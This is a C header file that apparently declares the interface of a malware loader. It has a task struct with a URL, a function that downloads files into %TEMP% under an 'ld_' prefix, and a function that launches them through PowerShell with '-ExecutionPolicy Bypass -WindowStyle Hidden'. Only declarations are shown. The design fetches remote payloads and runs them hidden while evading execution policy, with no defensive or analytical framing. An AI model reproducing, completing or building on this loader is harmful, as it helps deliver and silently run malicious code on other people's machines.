#pragma once

typedef struct {
    const char *name;
    const char *url;
    int active;
} loader_task;

/* downloads to %TEMP%\ld_<name>.<ext>; returns path length or 0 */
int loader_download(const loader_task *t, char *path, size_t n);

/* launches through powershell -ExecutionPolicy Bypass -WindowStyle Hidden */
int loader_execute(const char *path);
